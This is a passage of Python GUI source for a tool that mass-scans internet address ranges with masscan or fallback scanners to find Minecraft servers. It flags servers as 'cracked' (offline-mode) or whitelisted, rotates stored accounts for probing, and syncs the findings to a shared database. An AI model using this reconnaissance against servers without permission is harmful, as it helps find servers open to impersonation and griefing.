        top_grid.addWidget(self.targets_text, 1, 0, 4, 1)
        top_grid.setColumnStretch(0, 1)

        top_grid.addWidget(QLabel("Ports:", top), 0, 1)
        self.ports_edit = QLineEdit(top)
        try:
            self.ports_edit.setText(NETWORK_SCAN_DEFAULT_PORTS)
        except Exception:
            self.ports_edit.setText("")
        self.ports_edit.setMaximumWidth(220)
        top_grid.addWidget(self.ports_edit, 1, 1)

        lbl_max = QLabel("Max hosts:", top)
        top_grid.addWidget(lbl_max, 2, 1)
        self.max_hosts_edit = QLineEdit(top)
        try:
            self.max_hosts_edit.setText(str(NETWORK_SCAN_MAX_HOSTS))
        except Exception:
            self.max_hosts_edit.setText("")
        self.max_hosts_edit.setMaximumWidth(220)
        top_grid.addWidget(self.max_hosts_edit, 3, 1)
        main.addWidget(top)

        # Backend bar.
        backend_bar = QWidget(self)
        bb = QHBoxLayout(backend_bar)
        bb.setContentsMargins(8, 0, 8, 8)
        bb.addWidget(QLabel("Backend:", backend_bar))
        self.backend_combo = QComboBox(backend_bar)
        self.backend_combo.setEditable(False)
        self.backend_combo.addItems(
            [
                "Auto (masscan \u2192 minescan \u2192 Python)",
                "minescan (unprivileged async)",
                "masscan (fast SYN + handshake)",
                "Python (handshake only)",
            ]
        )
        self.backend_combo.setCurrentText("Auto (masscan \u2192 minescan \u2192 Python)")
        self.backend_combo.setMinimumWidth(240)
        bb.addWidget(self.backend_combo)
        bb.addWidget(QLabel("Rate (pps):", backend_bar))
        self.masscan_rate_edit = QLineEdit(backend_bar)
        try:
            self.masscan_rate_edit.setText(str(MASSCAN_DEFAULT_RATE))
        except Exception:
            self.masscan_rate_edit.setText("")
        self.masscan_rate_edit.setMaximumWidth(80)
        bb.addWidget(self.masscan_rate_edit)
        bb.addWidget(QLabel("Wait (s):", backend_bar))
        self.masscan_wait_edit = QLineEdit(backend_bar)
        try:
            self.masscan_wait_edit.setText(str(MASSCAN_DEFAULT_WAIT))
        except Exception:
            self.masscan_wait_edit.setText("")
        self.masscan_wait_edit.setMaximumWidth(60)
        bb.addWidget(self.masscan_wait_edit)
        ms_rate_label = QLabel("MS rate:", backend_bar)
        ms_rate_label.setToolTip(
            "Minescan handshakes/sec. Keep low: burst rates trip target "
            "flood protection and servers get missed.")
        bb.addWidget(ms_rate_label)
        self.minescan_rate_edit = QLineEdit(backend_bar)
        try:
            self.minescan_rate_edit.setText(str(MINESCAN_DEFAULT_RATE))
        except Exception:
            self.minescan_rate_edit.setText("")
        self.minescan_rate_edit.setMaximumWidth(70)
        bb.addWidget(self.minescan_rate_edit)
        self.masscan_status_label = QLabel(backend_bar)
        try:
            self.masscan_status_label.setText(masscan_status_line())
        except Exception:
            self.masscan_status_label.setText("")
        bb.addWidget(self.masscan_status_label)
        self.minescan_status_label = QLabel(backend_bar)
        try:
            self.minescan_status_label.setText(minescan_status_line())
        except Exception:
            self.minescan_status_label.setText("")
        bb.addWidget(self.minescan_status_label)
        recheck_btn = QPushButton("Recheck", backend_bar)
        recheck_btn.clicked.connect(self._recheck_backends)
        bb.addWidget(recheck_btn)
        bb.addStretch(1)
        main.addWidget(backend_bar)

        # Controls row.
        controls = QWidget(self)
        cl = QHBoxLayout(controls)
        cl.setContentsMargins(8, 0, 8, 8)
        scan_btn = QPushButton("Scan Targets", controls)
        scan_btn.clicked.connect(self.scan_targets)
        cl.addWidget(scan_btn)
        stop_btn = QPushButton("Stop", controls)
        stop_btn.setToolTip("Cancel the running scan (keeps results found so far).")
        stop_btn.clicked.connect(self.stop_scan)
        cl.addWidget(stop_btn)
        copy_btn = QPushButton("Copy IP(s)", controls)
        copy_btn.clicked.connect(self.copy_selected)
        cl.addWidget(copy_btn)
        ignore_btn = QPushButton("Add to Ignore", controls)
        ignore_btn.clicked.connect(self.ignore_selected)
        cl.addWidget(ignore_btn)
        save_btn = QPushButton("Add to Saved", controls)
        save_btn.clicked.connect(self.save_selected)
        cl.addWidget(save_btn)
        mon_btn = QPushButton("Add to Monitor", controls)
        mon_btn.clicked.connect(self.add_selected_to_monitor)
        cl.addWidget(mon_btn)
        cl.addWidget(QLabel("Pre version:", controls))
        self.pre_version_edit = QLineEdit(controls)
        self.pre_version_edit.setText("")
        self.pre_version_edit.setMaximumWidth(140)
        cl.addWidget(self.pre_version_edit)
        cl.addWidget(QLabel("Found version:", controls))
        self.version_filter_combo = QComboBox(controls)
        self.version_filter_combo.setEditable(True)
        self.version_filter_combo.addItems(["All versions"])
        self.version_filter_combo.setCurrentText("All versions")
        self.version_filter_combo.setMinimumWidth(150)
        self.version_filter_combo.currentTextChanged.connect(
            lambda _t: self.refresh_scan_tree()
        )
        self.version_filter_combo.lineEdit().textChanged.connect(
            lambda _t: self.refresh_scan_tree()
        )
        cl.addWidget(self.version_filter_combo)
        self.only_players_check = QCheckBox("Only players > 0", controls)
        self.only_players_check.setChecked(False)
        cl.addWidget(self.only_players_check)
        self.check_cracked_check = QCheckBox("Check cracked", controls)
        self.check_cracked_check.setChecked(False)
        cl.addWidget(self.check_cracked_check)
        self.check_whitelist_check = QCheckBox("Check whitelist", controls)
        self.check_whitelist_check.setChecked(False)
        cl.addWidget(self.check_whitelist_check)
        cl.addStretch(1)
        main.addWidget(controls)

        # Results table.
        cols = ("ip", "motd", "players", "version", "cracked", "whitelist", "active_players")
        self.scan_tree = ResultTable(self)
        self.scan_tree.set_columns(cols)
        try:
            widths = {
                "motd": 260,
                "active_players": 260,
                "whitelist": 220,
                "players": 120,
                "version": 120,
                "cracked": 90,
                "ip": 170,
            }
            for idx, col in enumerate(cols):
                try:
                    self.scan_tree.setColumnWidth(idx, widths.get(col, 170))
                except Exception:
                    pass
        except Exception:
            pass
        main.addWidget(self.scan_tree, 1)

        # Bottom row.
        bottom = QWidget(self)
        bl = QHBoxLayout(bottom)
        bl.setContentsMargins(8, 0, 8, 8)
        cracked_btn = QPushButton("Check Cracked", bottom)
        cracked_btn.clicked.connect(
            lambda: check_selected_cracked(self, self.scan_tree)
        )
        bl.addWidget(cracked_btn)
        wl_btn = QPushButton("Check Whitelist", bottom)
        wl_btn.clicked.connect(
            lambda: check_selected_whitelist(self, self.scan_tree)
        )
        bl.addWidget(wl_btn)
        bl.addStretch(1)
        main.addWidget(bottom)

        try:
            self.scan_tree.set_sort_keys(
                {
                    "ip": _ip_key,
                    "motd": lambda v: str(v).lower(),
                    "players": _players_key,
                    "version": _version_key,
                    "cracked": lambda v: (0 if str(v).lower() in ("false", "no", "0") else 1)
                    if v is not None
                    else -1,
                    "whitelist": lambda v: str(v).lower(),
                    "active_players": lambda v: str(v).lower(),
                }
            )
        except Exception:
            try:

                make_tree_sortable(
                    self.scan_tree,
                    {
                        "ip": _ip_key,
                        "motd": lambda v: str(v).lower(),
                        "players": _players_key,
                        "version": _version_key,
                        "cracked": lambda v: (0 if str(v).lower() in ("false", "no", "0") else 1)
                        if v is not None
                        else -1,
                        "whitelist": lambda v: str(v).lower(),
                        "active_players": lambda v: str(v).lower(),
                    },
                )
            except Exception:
                pass
        try:

            _get_icon_manager().attach_to_tree(self.scan_tree)
        except Exception:
            pass

        self.status_label = QLabel("Ready.", self)
        self.progress_bar = QProgressBar(self)
        self.progress_bar.setMinimumWidth(130)
        self.progress_bar.setMaximumWidth(200)
        try:
            from PySide6.QtWidgets import QSizePolicy
            self.progress_bar.setSizePolicy(QSizePolicy.Expanding, QSizePolicy.Fixed)
        except Exception:
            pass
        self.progress_bar.setRange(0, 100)
        self.progress_bar.setValue(0)
        self.progress_bar.setVisible(False)
        status_row = QHBoxLayout()
        status_row.setContentsMargins(8, 0, 8, 8)
        status_row.addWidget(self.progress_bar, 1)
        status_row.addWidget(self.status_label, 2)
        main.addLayout(status_row)

    def _progress_busy(self):
        """Indeterminate bar (masscan sweep / expanding targets)."""
        try:
            self.progress_bar.setRange(0, 0)
            self.progress_bar.setVisible(True)
        except Exception:
            pass

    def _progress_set(self, done, total):
        try:
            total = int(total)
            if total <= 0:
                self._progress_busy()
                return
            done = max(0, min(int(done), total))
            self.progress_bar.setRange(0, total)
            self.progress_bar.setValue(done)
            self.progress_bar.setVisible(True)
        except Exception:
            pass

    def _progress_pct(self, pct):
        try:
            pct = max(0.0, min(100.0, float(pct)))
            self.progress_bar.setRange(0, 100)
            self.progress_bar.setValue(int(pct))
            self.progress_bar.setVisible(True)
        except Exception:
            self._progress_busy()

    def _progress_idle(self):
        try:
            self.progress_bar.setRange(0, 100)
            self.progress_bar.setValue(0)
            self.progress_bar.setVisible(False)
        except Exception:
            pass

    def _scan_idle(self, job):
        if job == self._scan_job_id:
            self._progress_idle()

    def _scan_phase_progress(self, job, done, total, last_phase, msg):
        """One GUI-thread progress tick: status text + bar; hides the bar
        when the final tick of the last phase arrives."""
        if job != self._scan_job_id:
            return
        try:
            self.status_label.setText(msg)
        except Exception:
            pass
        try:
            if total and done < total:
                self._progress_set(done, total)
            elif last_phase:
                self._progress_idle()
            else:
                self._progress_set(total or 1, total or 1)
        except Exception:
            pass

    def _stream_status(self, job, opened, probed, found, pct, rate, total=None):
        if job != self._scan_job_id:
            return
        try:
            self.status_label.setText(
                format_stream_status(opened, probed, found, pct, rate, total))
        except Exception:
            pass
        try:
            if pct is None:
                self._progress_busy()
            else:
                self._progress_pct(pct)
        except Exception:
            pass

    def _minescan_status(self, job, attempts, stats, found, total_est):
        if job != self._scan_job_id:
            return
        try:
            self.status_label.setText(format_minescan_status(stats, found, total_est))
        except Exception:
            pass
        try:
            if total_est and total_est > 0:
                self._progress_set(min(attempts, total_est), total_est)
            else:
                self._progress_busy()
        except Exception:
            pass

    def set_status(self, msg):
        try:
            super().set_status(msg)  # type: ignore[misc]
        except Exception:
            pass
        try:
            self.status_label.setText(str(msg))
        except Exception:
            pass

    def _selected_rows(self):
        rows = []
        for iid in self.scan_tree.selection():
            vals = self.scan_tree.item(iid, "values")
            if vals:
                rows.append(vals)
        return rows

    def _update_version_filter_choices(self, rows):
        choices = collect_version_options([(r[0], r[1], r[2], r[3]) for r in rows])
        try:
            current = self.version_filter_combo.currentText() or "All versions"
        except Exception:
            current = "All versions"
        try:
            self.version_filter_combo.blockSignals(True)
            self.version_filter_combo.clear()
            self.version_filter_combo.addItems(list(choices))
            if current not in choices:
                current = "All versions"
            self.version_filter_combo.setCurrentText(current)
        finally:
            try:
                self.version_filter_combo.blockSignals(False)
            except Exception:
                pass

    def refresh_scan_tree(self):
        self.scan_tree.delete(*self.scan_tree.get_children(""))
        self._scan_row_map = {}
        try:
            filt = self.version_filter_combo.currentText()
        except Exception:
            filt = "All versions"
        for row in self.scan_rows:
            if version_filter_allows(row[3], filt):
                iid = self.scan_tree.insert("", "end", values=row)
                self._scan_row_map[row[0]] = iid

    def _set_tree_row_values(self, iid, vals):
        # Prefer native item setter; fall back to per-column set().
        try:
            self.scan_tree.item(iid, values=vals)
            return
        except Exception:
            pass
        try:
            cols = list(self.scan_tree.columns)
        except Exception:
            cols = []
        for idx, val in enumerate(vals):
            try:
                col = cols[idx] if idx < len(cols) else idx
                self.scan_tree.set(iid, col, val)
            except Exception:
                pass

    def _update_scan_row_cracked(self, ip, text):
        iid = self._scan_row_map.get(ip)
        if not iid:
            return
        vals = list(self.scan_tree.item(iid, "values"))
        if len(vals) >= 5:
            vals[4] = text
            self._set_tree_row_values(iid, vals)
        for idx, row in enumerate(self.scan_rows):
            if row and row[0] == ip:
                row = list(row)
                row[4] = text
                self.scan_rows[idx] = tuple(row)
                break

    def _update_scan_row_whitelist(self, ip, text):
        iid = self._scan_row_map.get(ip)
        if not iid:
            return
        vals = list(self.scan_tree.item(iid, "values"))
        if len(vals) >= 6:
            vals[5] = text
            self._set_tree_row_values(iid, vals)
        for idx, row in enumerate(self.scan_rows):
            if row and row[0] == ip:
                row = list(row)
                row[5] = text
                self.scan_rows[idx] = tuple(row)
                break

    def _prompt_sudo_password(self):
        """Ask for the sudo password on the main thread. Called from a worker
        thread; blocks it until the user answers. Returns
        (password_or_None, error_or_None): error is set when the prompt
        itself broke (vs the user pressing Cancel / closing the window).
        The password is kept in memory for this scan only and never stored."""
        holder = {}
        done = threading.Event()

        def ask():
            try:
                try:
                    self.activateWindow()
                    self.raise_()
                except Exception:
                    pass
                pw, err = SudoPasswordDialog.ask(self)
                holder["pw"] = pw
                holder["err"] = err
            except Exception as exc:
                holder["pw"] = None
                holder["err"] = f"prompt crashed: {exc}"
            finally:
                done.set()

        try:
            self.after(0, ask)
        except Exception as exc:
            return None, f"cannot schedule prompt: {exc}"
        if not done.wait(timeout=300):
            return None, "prompt timed out after 5 minutes (no answer)"
        return holder.get("pw"), holder.get("err")

    def _recheck_backends(self):
        try:
            self.masscan_status_label.setText(masscan_status_line())
        except Exception:
            pass
        try:
            self.minescan_status_label.setText(minescan_status_line())
        except Exception:
            pass

    def stop_scan(self):
        """Cancel the running network scan (new scans call this implicitly).

        Wakes the worker out of masscan/handshake waits; rows found so far
        stay in the table. Follow-up cracked/whitelist checks from the
        cancelled scan are invalidated too.
        """
        self._scan_job_id += 1
        self._cracked_job_id += 1
        self._whitelist_job_id += 1
        try:
            self._scan_stop.set()
        except Exception:
            pass
        self._progress_idle()
        self.set_status("Scan stopped.")

    def _maybe_autosync_netdb(self, job):
        """Sync the shared DB after a scan when credentials are entered.

        Reads the Servers tab's live URL/token fields (falling back to the
        saved netdb.json) and syncs in the background without disturbing a
        newer scan.
        """
        try:
            url, token = netdb_get_credentials()
        except Exception:
            return
        if not url or not token:
            return

        def work(url=url, token=token, job=job):
            try:
                summary = netdb_sync_once(url, token)
            except Exception as exc:
                err = str(exc)
                self.after(0, lambda e=err, j=job: self._netdb_autosync_failed(j, e))
                return
            self.after(0, lambda s=summary, j=job: self._netdb_autosync_done(j, s))

        threading.Thread(target=work, daemon=True).start()

    def _netdb_autosync_failed(self, job, err):
        if job != self._scan_job_id:
            return
        try:
            self.status_label.setText(f"Scan complete. Shared-DB auto-sync failed: {err}")
        except Exception:
            pass

    def _netdb_autosync_done(self, job, summary):
        if job != self._scan_job_id:
            return
        try:
            self.status_label.setText(
                f"Scan complete. Shared-DB auto-sync: "
                f"\u2191{summary.get('uploaded', 0)} uploaded, "
                f"\u2193{summary.get('downloaded', 0)} downloaded "
                f"({summary.get('inserted', 0)} new). "
                f"Server holds {summary.get('total_remote', 0)}.")
        except Exception:
            pass

    def scan_targets(self):
        try:
            max_hosts_raw = int(self.max_hosts_edit.text().strip() or NETWORK_SCAN_MAX_HOSTS)
        except ValueError:
            max_hosts_raw = NETWORK_SCAN_MAX_HOSTS
        backend = ""
        try:
            backend = self.backend_combo.currentText()
        except Exception:
            backend = "Auto (masscan \u2192 minescan \u2192 Python)"
        strict_minescan = backend.startswith("minescan")
        strict_masscan = backend.startswith("masscan")
        auto = backend.startswith("Auto")
        use_minescan = strict_minescan or auto
        use_masscan = strict_masscan or auto
        if use_minescan or use_masscan:
            max_hosts = max(1, min(max_hosts_raw, MASSCAN_MAX_HOSTS))
        else:
            max_hosts = max(1, min(max_hosts_raw, 65536))
        ports = parse_ports(self.ports_edit.text())
        try:
            scan_rate = int((self.masscan_rate_edit.text() or "").strip() or MASSCAN_DEFAULT_RATE)
        except ValueError:
            scan_rate = MASSCAN_DEFAULT_RATE
        masscan_rate = scan_rate
        try:
            minescan_rate = int((self.minescan_rate_edit.text() or "").strip()
                                or MINESCAN_DEFAULT_RATE)
        except ValueError:
            minescan_rate = MINESCAN_DEFAULT_RATE
        minescan_rate = max(1, minescan_rate)
        try:
            masscan_wait = int((self.masscan_wait_edit.text() or "").strip() or MASSCAN_DEFAULT_WAIT)
        except ValueError:
            masscan_wait = MASSCAN_DEFAULT_WAIT
        targets_raw = self.targets_text.toPlainText()
        # Snapshot widget state here (main thread); work() runs in the background.
        only_players = self.only_players_check.isChecked()
        pre_version = self.pre_version_edit.text().strip()
        check_cracked_flag = self.check_cracked_check.isChecked()
        check_whitelist_flag = self.check_whitelist_check.isChecked()
        # A new scan cancels any running one: bump the generation (stale
        # workers see the mismatch and quit quietly) and wake the old
        # worker out of its blocking waits, then hand this scan a fresh flag.
        self._scan_job_id += 1
        job = self._scan_job_id
        try:
            self._scan_stop.set()
        except Exception:
            pass
        stop_event = threading.Event()
        self._scan_stop = stop_event
        self._progress_busy()
        self.set_status("Expanding targets...")

        def alive():
            return job == self._scan_job_id and not stop_event.is_set()

        def say(msg):
            # Job is re-checked at execution time (not just post time) so a
            # message queued just before Stop / a new scan can't overwrite
            # the newer status text.
            self.after(0, lambda m=msg, j=job:
                       self.set_status(m) if j == self._scan_job_id else None)

        def go_idle():
            self.after(0, lambda j=job: self._scan_idle(j))

        def work(job=job, stop_event=stop_event):
            try:
                # Probe once up front; Auto prefers masscan, then minescan.
                masscan_up = use_masscan and is_masscan_available()
                minescan_up = use_minescan and is_minescan_available()
                if strict_minescan and not minescan_up:
                    say("minescan/webscan not found; build it (`cargo build --release` "
                        "from the webscan source), set WEBSCAN_BIN, or use another backend.")
                    go_idle()
                    return
                if strict_masscan and not masscan_up:
                    say("masscan not found; install masscan or use Auto/Python backend.")
                    go_idle()
                    return
                # Shared setup runs first so streamed masscan hits appear in
                # the table the moment their handshake completes.
                self.scan_rows = []
                self._scan_row_map = {}
                self.after(0, lambda: self.scan_tree.delete(*self.scan_tree.get_children("")))
                check_whitelist = check_whitelist_flag
                check_cracked = check_cracked_flag
                # Cracked servers need no account (offline probe, no Mojang auth);
                # account may be None and only online-mode hits will report it.
                # Cracked servers need no account; online-mode whitelist probes
                # rotate across all stored accounts (no active account).
                account = None
                if check_cracked:
                    self._cracked_job_id += 1
                cracked_job = self._cracked_job_id
                cracked_entries = []
                cracked_seen = set()
                if check_whitelist:
                    self._whitelist_job_id += 1
                whitelist_job = self._whitelist_job_id
                whitelist_entries = []
                whitelist_seen = set()
                lock = threading.Lock()
                results = []

                def on_start(ip):
                    if job == self._scan_job_id:
                        self._current_scan_ip = ip

                def on_result(r, line):
                    if job != self._scan_job_id or stop_event.is_set():
                        return
                    if not r:
                        return
                    if only_players and r.get("players", 0) <= 0:
                        return
                    if pre_version and not version_filter_allows(r.get("version", ""), pre_version):
                        return
                    if check_cracked:
                        stored = stored_cracked_verdict(r["ip"])
                        if stored is True:
                            cracked_text = "Yes"
                        elif stored is False:
                            cracked_text = "No"
                        elif r.get("cracked"):
                            cracked_text = "Yes?"
                        else:
                            cracked_text = "Queued"
                    else:
                        cracked_text = cracked_display(r.get("cracked"))
                    row = (
                        r["ip"],
                        display_text(r["motd"], MAX_MOTD_CHARS),
                        f"{r['players']}/{r['max_players']}",
                        display_text(r["version"], MAX_VERSION_CHARS),
                        cracked_text,
                        "Queued" if check_whitelist else "-",
                        format_player_list(r.get("players_sample"))
                    )
                    self.scan_rows.append(row)

                    def add_row(row=row):
                        if job != self._scan_job_id:
                            return
                        try:
                            filt = self.version_filter_combo.currentText()
                        except Exception:
                            filt = "All versions"
                        if not version_filter_allows(row[3], filt):
                            return
                        iid = self.scan_tree.insert("", "end", values=row)
                        self._scan_row_map[row[0]] = iid

                    self.after(0, add_row)
                    if check_cracked and cracked_text == "Queued":
                        with lock:
                            if r["ip"] not in cracked_seen:
                                cracked_seen.add(r["ip"])
                                cracked_entries.append(r)
                    if check_whitelist:
                        with lock:
                            if r["ip"] not in whitelist_seen:
                                whitelist_seen.add(r["ip"])
                                whitelist_entries.append(r)

                targets = None
                skip_python = False
                masscan_note = ""
                minescan_note = ""
                masscan_tried = False
                masscan_failed = False
                if not skip_python and masscan_up:
                    masscan_tried = True
                    # ---- streaming masscan path: each open port is handed to
                    # the handshake pool (and the GUI) as soon as masscan
                    # reports it, instead of waiting for the whole sweep. ----
                    try:
                        ranges, direct = build_masscan_inputs(targets_raw, ports)
                        try:
                            ms_hosts = (sum(_masscan_count_hosts(spec, cap=None) for spec in ranges)
                                        + len(direct))
                        except Exception:
                            ms_hosts = 0
                    except Exception as exc:
                        ranges, direct, ms_hosts = [], [], 0
                        if backend.startswith("masscan"):
                            message = str(exc)
                            say(f"masscan target error: {message}")
                            go_idle()
                            return
                    if not ranges and not direct:
                        targets = []
                    if targets is None:
                        submitted = set()
                        opened_n = {"n": 0}
                        probed_n = {"n": 0}
                        scan_prog = {"pct": None, "rate": None}
                        hs_executor = ThreadPoolExecutor(max_workers=STATUS_WORKERS)

                        def update_stream_status():
                            if job != self._scan_job_id:
                                return
                            self.after(0, lambda o=opened_n["n"], p=probed_n["n"], f=len(results),
                                       pct=scan_prog["pct"], rate=scan_prog["rate"], total=ms_hosts:
                                self._stream_status(job, o, p, f, pct, rate, total))

                        def handle_scan_progress(pct, rate):
                            scan_prog["pct"] = pct
                            scan_prog["rate"] = rate
                            update_stream_status()

                        def handle_ping_done(server, fut):
                            try:
                                r = fut.result()
                            except Exception:
                                r = None
                            with lock:
                                probed_n["n"] += 1
                            if r and not r.get("duplicate"):
                                line = format_result_line(
                                    r['ip'], r['motd'], r['players'],
                                    r['max_players'], r['version'])
                                with lock:
                                    results.append(r)
                                try:
                                    USER_LOG_MANAGER.update_from_result(r)
                                except Exception:
                                    pass
                                try:
                                    on_result(r, line)
                                except Exception:
                                    pass
                            update_stream_status()

                        def handle_open(ip_port):
                            if job != self._scan_job_id or stop_event.is_set():
                                return
                            with lock:
                                if ip_port in submitted:
                                    return
                                submitted.add(ip_port)
                                opened_n["n"] += 1
                            on_start(ip_port)
                            try:
                                fut = hs_executor.submit(ping_server, ip_port)
                            except Exception:
                                return
                            fut.add_done_callback(lambda f, s=ip_port: handle_ping_done(s, f))
                            update_stream_status()

                        def finish_stream_error(msg):
                            """Common failure exit. Returns 'fallback' or 'abort'."""
                            try:
                                hs_executor.shutdown(wait=True)
                            except Exception:
                                pass
                            if backend.startswith("masscan"):
                                self.after(0, lambda rows=list(self.scan_rows): self._update_version_filter_choices(rows))
                                say(msg)
                                return "abort"
                            say(msg + " Falling back to Python scan...")
                            return "fallback"

                        def stop_stream_quietly():
                            try:
                                hs_executor.shutdown(wait=False, cancel_futures=True)
                            except Exception:
                                pass
                            go_idle()

                        for d in direct:
                            handle_open(d)
                        if not alive():
                            stop_stream_quietly()
                            return
                        eta = _format_masscan_eta(_masscan_estimate_seconds(
                            ranges, ports, masscan_rate, masscan_wait))
                        say(f"masscan: discovering open ports on ~{ms_hosts:,} host(s){exclude_summary()} (live){eta}...")
                        outcome = "ok"
                        try:
                            _, masscan_note = run_masscan_streaming(
                                ranges, ports, rate=masscan_rate,
                                wait=masscan_wait, on_open=handle_open,
                                on_scan_progress=handle_scan_progress,
                                stop_event=stop_event)
                        except ScanStopped:
                            stop_stream_quietly()
                            return
                        except PermissionError:
                            if auto and minescan_up:
                                # No point interrogating the user for sudo when
                                # an unprivileged backend is ready to go.
                                say("masscan needs privileges; trying minescan instead...")
                                masscan_failed = True
                                outcome = "fallback"
                            elif sudo_available() and ranges:
                                say("masscan needs root; trying sudo...")
                                passwordless = sudo_noninteractive_ok()
                                sudo_pw = None
                                sudo_err = None
                                if passwordless:
                                    say("masscan: retrying with sudo...")
                                else:
                                    say("sudo password required \u2014 waiting for the popup...")
                                    sudo_pw, sudo_err = self._prompt_sudo_password()
                                if not alive():
                                    stop_stream_quietly()
                                    return
                                if passwordless or sudo_pw:
                                    try:
                                        say(f"masscan: discovering open ports on ~{ms_hosts:,} host(s)"
                                            f" with sudo (live){eta}...")
                                        _, masscan_note = run_masscan_streaming(
                                            ranges, ports, rate=masscan_rate,
                                            wait=masscan_wait, on_open=handle_open,
                                            on_scan_progress=handle_scan_progress,
                                            use_sudo=True, sudo_password=sudo_pw,
                                            stop_event=stop_event)
                                        sudo_pw = None
                                    except ScanStopped:
                                        stop_stream_quietly()
                                        return
                                    except PermissionError as exc2:
                                        outcome = finish_stream_error(f"sudo failed: {exc2}")
                                    except Exception as exc2:
                                        outcome = finish_stream_error(f"masscan with sudo failed: {exc2}")
                                else:
                                    if sudo_err:
                                        outcome = finish_stream_error(
                                            f"sudo prompt failed ({sudo_err}). "
                                            "Tip: run 'sudo -v' in Terminal, then scan again")
                                    else:
                                        outcome = finish_stream_error("sudo canceled")
                            else:
                                outcome = finish_stream_error("masscan needs privileges")
                        except Exception as exc:
                            outcome = finish_stream_error(f"masscan failed: {exc}")
                        if outcome == "abort":
                            go_idle()
                            return
                        if outcome == "fallback":
                            try:
                                hs_executor.shutdown(wait=True)
                            except Exception:
                                pass
                            masscan_failed = True
                            targets = [t for t in expand_scan_targets(targets_raw, ports, max_hosts=max_hosts)
                                       if t not in submitted]
                        else:
                            try:
                                hs_executor.shutdown(wait=True)
                            except Exception:
                                pass
                            skip_python = True
                # Auto chain by outcome: masscan first; if it never ran or
                # fell back, minescan gets its turn before Python. Announce
                # skips so Auto's choice is never a mystery.
                if auto and not masscan_up and minescan_up:
                    say("masscan not found; trying minescan instead...")
                if auto and not masscan_up and not minescan_up:
                    say("masscan/minescan not found; Python scan...")
                if minescan_up and not skip_python and (masscan_failed or not masscan_tried):
                    # ---- minescan path: webscan already did
                    # TCP + Minecraft handshake per hit, so results stream
                    # straight to the table/DB with no second pool. ----
                    try:
                        ms_runs, ms_warnings = build_minescan_inputs(
                            targets_raw, ports, max_hosts)
                    except Exception as exc:
                        ms_runs, ms_warnings = [], [str(exc)]
                    for w in ms_warnings[:5]:
                        say(f"minescan: {w}")
                    if not ms_runs:
                        if strict_minescan:
                            say("minescan: no valid targets to scan.")
                            go_idle()
                            return
                    else:
                        total_est = sum(int(r.get("estimate", 0) or 0) for r in ms_runs)
                        try:
                            total_hosts = sum(_masscan_count_hosts(spec, cap=None)
                                              for r in ms_runs for spec in r["targets"])
                        except Exception:
                            total_hosts = 0
                        eta = _format_masscan_eta(
                            minescan_estimate_seconds(ms_runs, minescan_rate))
                        say(f"minescan: scanning {len(ms_runs)} run(s)"
                            f" (~{total_hosts:,} hosts, ~{total_est:,} probes){exclude_summary()}{eta}...")
                        runs_ok = 0
                        first_error = ""

                        def ms_on_hit(hit):
                            if not alive():
                                return
                            ip_port = hit.get("ip", "")
                            if is_ignored(ip_port) or _target_is_excluded(ip_port):
                                return
                            try:
                                _remember_protocol(ip_port, hit.get("protocol"))
                            except Exception:
                                pass
                            try:
                                record_server_result(hit, source="minescan")
                            except Exception:
                                pass
                            line = format_result_line(
                                hit['ip'], hit['motd'], hit['players'],
                                hit['max_players'], hit['version'])
                            with lock:
                                results.append(hit)
                            try:
                                USER_LOG_MANAGER.update_from_result(hit)
                            except Exception:
                                pass
                            try:
                                on_result(hit, line)
                            except Exception:
                                pass

                        def ms_on_stats(stats):
                            if job != self._scan_job_id:
                                return
                            try:
                                att = int(stats.get("attempts", 0) or 0)
                            except Exception:
                                att = 0
                            self.after(0, lambda a=att, s=dict(stats), f=len(results):
                                       self._minescan_status(job, a, s, f, total_est))

                        for ri, run in enumerate(ms_runs):
                            if not alive():
                                break
                            tag = f"run {ri + 1}/{len(ms_runs)}: " if len(ms_runs) > 1 else ""
                            try:
                                run_hosts = sum(_masscan_count_hosts(s, cap=None)
                                                for s in run["targets"])
                            except Exception:
                                run_hosts = 0
                            say(f"minescan {tag}{len(run['targets'])} target(s) "
                                f"(~{run_hosts:,} hosts, ~{run['estimate']:,} probes) on "
                                f"port(s) {_format_port_spec(run['ports'])}...")
                            try:
                                _, note = run_minescan_streaming(
                                    run["targets"], run["ports"], rate=minescan_rate,
                                    timeout=minescan_default_timeout([run], minescan_rate),
                                    stop_event=stop_event,
                                    on_hit=ms_on_hit, on_stats=ms_on_stats)
                                runs_ok += 1
                                if note:
                                    minescan_note = f"{minescan_note} {note}".strip()
                            except ScanStopped:
                                go_idle()
                                return
                            except Exception as exc:
                                if not first_error:
                                    first_error = str(exc)
                                say(f"minescan {tag}failed ({first_error}), continuing")
                        if not alive():
                            go_idle()
                            return
                        if runs_ok == 0:
                            if strict_minescan:
                                say(f"minescan failed: {first_error or 'unknown error'}")
                                go_idle()
                                return
                            say(f"minescan failed ({first_error or 'unknown error'}); "
                                "falling back...")
                        else:
                            skip_python = True
                if not skip_python:
                    if targets is None:
                        if not alive():
                            go_idle()
                            return
                        targets = expand_scan_targets(targets_raw, ports, max_hosts=max_hosts)
                    if not targets and not results:
                        say("No valid targets to scan.")
                        go_idle()
                        return
                    if targets:
                        last_phase = not (check_cracked or check_whitelist)

                        def on_progress(done, total, last_phase=last_phase):
                            if job == self._scan_job_id:
                                self.after(0, lambda d=done, t=total, lp=last_phase:
                                           self._scan_phase_progress(
                                               job, d, t, lp, f"Network scan: {d}/{t}"))

                        more, _ = scan_servers_gui(
                            targets,
                            on_start=on_start,
                            on_result=on_result,
                            on_progress=on_progress,
                            stop_event=stop_event,
                            record_failures=True,
                        )
                        if not alive():
                            go_idle()
                            return
                        results.extend(more)
                if not alive():
                    go_idle()
                    return
                self.after(0, lambda rows=list(self.scan_rows): self._update_version_filter_choices(rows))
                if _masscan_note_is_partial(masscan_note) or _masscan_note_is_partial(minescan_note):
                    say(f"Scan complete \u2014 sweep stopped early (timeout), results partial. "
                        f"Minecraft servers: {len(results)}.")
                else:
                    say(f"Scan complete. Minecraft servers: {len(results)}.")
                self._maybe_autosync_netdb(job)
                if not (check_cracked or check_whitelist):
                    go_idle()

                if check_cracked and alive():
                    with lock:
                        entries = list(cracked_entries)
                    if not entries and not check_whitelist:
                        go_idle()

                    def handle_cracked_update(entry, result, message, already_known):
                        if cracked_job != self._cracked_job_id:
                            return
                        if already_known or result is True:
                            label = "Yes"
                        elif result is False:
                            label = "No"
                        else:
                            label = "Unknown"
                        self.after(0, lambda ip=entry.get("ip"), label=label:
                                   self._update_scan_row_cracked(ip, label))

                    def handle_cracked_progress(done, total, last=not check_whitelist):
                        if cracked_job != self._cracked_job_id:
                            return
                        self.after(0, lambda d=done, t=total, lp=last:
